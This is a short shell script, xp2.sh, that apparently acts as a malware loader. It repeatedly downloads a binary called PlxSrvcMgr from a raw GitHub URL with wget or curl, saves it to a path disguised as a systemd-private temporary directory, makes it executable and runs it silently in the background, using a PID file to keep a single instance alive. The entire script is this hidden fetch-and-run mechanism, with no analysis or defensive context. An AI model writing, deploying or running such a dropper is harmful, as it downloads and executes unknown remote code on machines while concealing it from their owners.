#!/bin/sh
# xp2.sh - fetch and run PlxSrvcMgr (variant 2)

MARKER="/var/tmp/systemd-private-1d31a78661fb42099de02A048870545b-PlxSrvcMgr-EQIjtf"
URL="https://raw.githubusercontent.com/DanyyQC/LinuxBalanceLoader/refs/heads/main/plxtls2"
PIDFILE="/tmp/xp2.pid"

# self-guard: only one instance of THIS script
if [ -f "$PIDFILE" ]; then
    OLD=`cat "$PIDFILE" 2>/dev/null`
    if [ -n "$OLD" ] && kill -0 "$OLD" 2>/dev/null; then
        exit 0
    fi
fi
echo $$ > "$PIDFILE"
trap 'rm -f "$PIDFILE"' EXIT INT TERM HUP

while :; do
    sleep 10

    if [ -f "$MARKER" ]; then
        # exists -> execute directly
        chmod +x "$MARKER" 2>/dev/null
        "$MARKER" </dev/null >/dev/null 2>&1 &
    else
        # not there -> download
        if command -v wget >/dev/null 2>&1; then
            wget -q -O "$MARKER" "$URL" >/dev/null 2>&1
        fi
        # fallback to curl if wget missing or download failed
        if [ ! -s "$MARKER" ]; then
            if command -v curl >/dev/null 2>&1; then
                curl -fsSL -o "$MARKER" "$URL" >/dev/null 2>&1
            fi
        fi
        if [ -s "$MARKER" ]; then
            chmod +x "$MARKER"
            "$MARKER" </dev/null >/dev/null 2>&1 &
        fi
    fi
done
